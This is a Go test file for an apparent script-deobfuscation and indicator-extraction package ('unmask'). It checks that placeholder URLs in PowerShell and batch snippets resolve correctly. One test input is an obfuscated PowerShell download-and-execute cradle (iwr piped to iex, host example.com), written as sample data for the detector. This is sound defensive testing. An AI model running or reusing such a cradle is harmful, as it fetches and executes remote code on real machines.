package unmask

import (
	"fmt"
	"strings"
	"testing"
	"time"
)

// A URL with a place that is still to be filled is no indicator once a later
// text shows it filled.
func TestPlaceholdersOfURLs(t *testing.T) {
	for _, tt := range []struct{ texts, want string }{
		{`iwr ('http://{0}/a{1}' -f $x)§iwr 'http://example.com/a.ps1'`, "http://example.com/a.ps1"},
		{`iwr "http://${h}/a"§iwr 'http://example.com/a'`, "http://example.com/a"},
		{`iwr "http://$h/a"§iwr 'http://example.com/a'`, "http://example.com/a"},
		{`iwr "http://$env:h/a"§iwr 'http://example.com/a'`, "http://example.com/a"},
		{`iwr http://%h%/a§iwr http://example.com/a`, "http://example.com/a"},
		{`iwr http://!h!/a§iwr http://example.com/a`, "http://example.com/a"},
		{`iwr http://example.com/$a§iwr http://example.com/`, "http://example.com/"},
		{`iwr 'http://EXAMPLE.com/{0}'§iwr 'http://example.com/a'`, "http://example.com/a"},

		{`iwr 'http://{0}/a'`, "http://{0}/a"},
		{`iwr 'http://{0}/a'; iwr 'http://example.com/a'`, "http://example.com/a http://{0}/a"},
		{`iwr 'http://{0}/a'§iwr 'http://example.com/b'`, "http://example.com/b http://{0}/a"},
		{`iwr 'http://a{0}b.example.com'§iwr 'http://a.example.com'`, "http://a.example.com http://a{0}b.example.com"},
		{`iwr 'http://example.com/a'§iwr 'http://{0}/a'`, "http://example.com/a http://{0}/a"},
		{`iwr 'http://{0}/a'§iwr 'http://example.com/a'; iwr 'http://{0}/a'`, "http://example.com/a http://{0}/a"},
		{`iwr 'http://example.com/a%20b%20c'§iwr 'http://example.com/ab'`, "http://example.com/a%20b%20c http://example.com/ab"},
	} {
		var got []string
		for _, i := range extractIOCs(strings.Split(tt.texts, "§")) {
			got = append(got, i.Value)
		}
		if s := strings.Join(got, " "); s != tt.want {
			t.Errorf("%s\n got %s\nwant %s", tt.texts, s, tt.want)
		}
	}
}

func TestPlaceholdersOfURLsRun(t *testing.T) {
	r := Run(`$h='exa'+'mple.com'; iwr "http://$h/a.ps1"|iex`, Options{})
	if len(r.IOCs) == 0 || r.IOCs[len(r.IOCs)-1] != (IOC{"url", "http://example.com/a.ps1"}) || strings.Contains(fmt.Sprint(r.IOCs), "$h") {
		t.Errorf("got %v", r.IOCs)
	}
}

func TestManyPlaceholders(t *testing.T) {
	const n = 20000
	var before, after strings.Builder
	for i := range n {
		fmt.Fprintf(&before, "http://{0}/x{1}%d ", i)
		fmt.Fprintf(&after, "http://example.com/%d ", i)
	}
	limit := 5 * time.Second
	if underRace() {
		limit *= 10
	}
	start := time.Now()
	extractIOCs([]string{before.String(), after.String()})
	if d := time.Since(start); d > limit {
		t.Errorf("took %v", d)
	}
}
